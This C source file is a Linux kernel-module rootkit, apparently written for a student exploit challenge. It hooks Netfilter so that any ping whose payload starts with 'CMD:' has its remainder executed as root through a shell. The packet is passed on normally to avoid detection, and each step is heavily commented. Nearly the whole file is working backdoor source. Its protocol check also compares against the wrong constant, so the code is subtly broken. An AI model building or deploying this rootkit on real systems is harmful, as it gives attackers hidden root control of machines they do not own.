/*
 * rootkit.c - Loadable Kernel Module (LKM) Rootkit
 * 
 * Uses a Netfilter hook to intercept incoming ICMP (ping) packets.
 * If the ping data field contains "CMD:<command>", the command is
 * executed as root using call_usermodehelper().
 *
 * Part of CVE-2017-5123 challenge - for educational purposes only.
 */

/* ============================================================
 * SECTION 1: HEADERS & IMPORTS
 * These are kernel library files we need, like #include in C
 * ============================================================ */

#include <linux/module.h>       /* Core LKM functions: module_init, module_exit */
#include <linux/kernel.h>       /* Kernel logging: printk() */
#include <linux/netfilter.h>    /* Netfilter framework: nf_hook_ops */
#include <linux/netfilter_ipv4.h> /* IPv4 hook points: NF_INET_PRE_ROUTING */
#include <linux/ip.h>           /* IP packet structure: iphdr */
#include <linux/icmp.h>         /* ICMP packet structure: icmphdr */
#include <linux/skbuff.h>       /* Socket buffer (packet container): sk_buff */

/* ============================================================
 * SECTION 2: MODULE METADATA
 * Information about this kernel module
 * ============================================================ */

MODULE_LICENSE("GPL");                      /* Required license for kernel modules */
MODULE_AUTHOR("Student");                   /* Author name */
MODULE_DESCRIPTION("ICMP Rootkit - Educational purposes only"); /* Description */

/* ============================================================
 * SECTION 3: MAGIC KEYWORD DEFINITION
 * The secret prefix the attacker puts in the ping data field
 * Example: ping data = "CMD:whoami"
 * ============================================================ */

#define MAGIC_CMD "CMD:"        /* Magic prefix to identify our commands */
#define MAGIC_LEN 4             /* Length of "CMD:" = 4 characters */

/* ============================================================
 * SECTION 4: THE NETFILTER HOOK FUNCTION
 * This is the heart of the rootkit.
 * This function is called by the kernel for EVERY incoming packet.
 * ============================================================ */

static unsigned int icmp_hook(
    void *priv,                         /* Private data (unused) */
    struct sk_buff *skb,                /* The packet (socket buffer) */
    const struct nf_hook_state *state)  /* Hook state info */
{
    struct iphdr  *ip_header;   /* Pointer to IP header of packet */
    struct icmphdr *icmp_header; /* Pointer to ICMP header of packet */
    unsigned char *data;         /* Pointer to data field of ping */
    int data_len;                /* Length of data field */
    char command[256];           /* Buffer to hold extracted command */

    /* ── Step 1: Get the IP header from the packet ── */
    ip_header = ip_hdr(skb);
    if (!ip_header)
        return NF_ACCEPT; /* Not a valid IP packet, let it pass */

    /* ── Step 2: Check if this is an ICMP (ping) packet ── */
    /* IP protocol number 1 = ICMP */
    if (ip_header->protocol != ICMP_ECHO)
        return NF_ACCEPT; /* Not ICMP, let it pass normally */

    /* ── Step 3: Get the ICMP header ── */
    icmp_header = icmp_hdr(skb);
    if (!icmp_header)
        return NF_ACCEPT;

    /* ── Step 4: Check if this is an ICMP ECHO REQUEST (ping) ── */
    /* ICMP type 8 = Echo Request (ping) */
    if (icmp_header->type != ICMP_ECHO)
        return NF_ACCEPT; /* Not a ping request, let it pass */

    /* ── Step 5: Get the data field of the ping packet ── */
    /* Data comes right after the ICMP header */
    data = (unsigned char *)icmp_header + sizeof(struct icmphdr);

    /* Calculate data length */
    data_len = skb->len - ip_header->ihl * 4 - sizeof(struct icmphdr);

    /* Make sure there is actually data */
    if (data_len <= 0)
        return NF_ACCEPT;

    /* ── Step 6: Check if data starts with our magic keyword "CMD:" ── */
    if (data_len > MAGIC_LEN && 
        memcmp(data, MAGIC_CMD, MAGIC_LEN) == 0) {

        /* ── Step 7: Extract the command after "CMD:" ── */
        /* Example: data = "CMD:whoami" → command = "whoami" */
        int cmd_len = min(data_len - MAGIC_LEN, (int)sizeof(command) - 1);
        memcpy(command, data + MAGIC_LEN, cmd_len);
        command[cmd_len] = '\0'; /* Null-terminate the string */

        /* Log the command to kernel log (visible via dmesg) */
        printk(KERN_INFO "rootkit: received command: %s\n", command);

        /* ── Step 8: Execute the command as ROOT ── */
        /* call_usermodehelper() runs a program from kernel space as root */
        /* We run: /bin/sh -c "<command>" */
        {
            char *argv[] = {
                "/bin/sh",          /* Shell to use */
                "-c",               /* Tell shell to run a command string */
                command,            /* The actual command */
                NULL                /* argv must be NULL terminated */
            };

            /* Minimal environment for the command */
            char *envp[] = {
                "HOME=/",
                "PATH=/sbin:/bin:/usr/sbin:/usr/bin",
                NULL
            };

            /* Execute command as root from kernel space */
            /* UMH_WAIT_EXEC = don't wait for command to finish */
            call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
        }
    }

    /* Always let the ping pass normally so attacker isn't detected */
    return NF_ACCEPT;
}

/* ============================================================
 * SECTION 5: NETFILTER HOOK CONFIGURATION
 * Tells the kernel: "call icmp_hook() for every incoming packet"
 * ============================================================ */

static struct nf_hook_ops icmp_hook_ops = {
    .hook     = icmp_hook,          /* Our hook function */
    .pf       = PF_INET,            /* IPv4 packets */
    .hooknum  = NF_INET_PRE_ROUTING,/* Intercept BEFORE routing decision */
    .priority = NF_IP_PRI_FIRST,    /* Highest priority - run first */
};

/* ============================================================
 * SECTION 6: MODULE INIT FUNCTION
 * Called when: sudo insmod rootkit.ko
 * Registers our Netfilter hook with the kernel
 * ============================================================ */

static int __init rootkit_init(void)
{
    /* Register the Netfilter hook */
    nf_register_net_hook(&init_net, &icmp_hook_ops);

    /* Log to kernel messages (check with: dmesg) */
    printk(KERN_INFO "rootkit: module loaded, ICMP hook active\n");

    return 0; /* 0 = success */
}

/* ============================================================
 * SECTION 7: MODULE EXIT FUNCTION
 * Called when: sudo rmmod rootkit
 * Unregisters our Netfilter hook from the kernel
 * ============================================================ */

static void __exit rootkit_exit(void)
{
    /* Unregister the Netfilter hook - clean up */
    nf_unregister_net_hook(&init_net, &icmp_hook_ops);

    printk(KERN_INFO "rootkit: module unloaded, ICMP hook removed\n");
}

/* ============================================================
 * SECTION 8: REGISTER INIT AND EXIT FUNCTIONS
 * Tells the kernel which functions to call on load/unload
 * ============================================================ */

module_init(rootkit_init); /* Called on: sudo insmod rootkit.ko */
module_exit(rootkit_exit); /* Called on: sudo rmmod rootkit      */
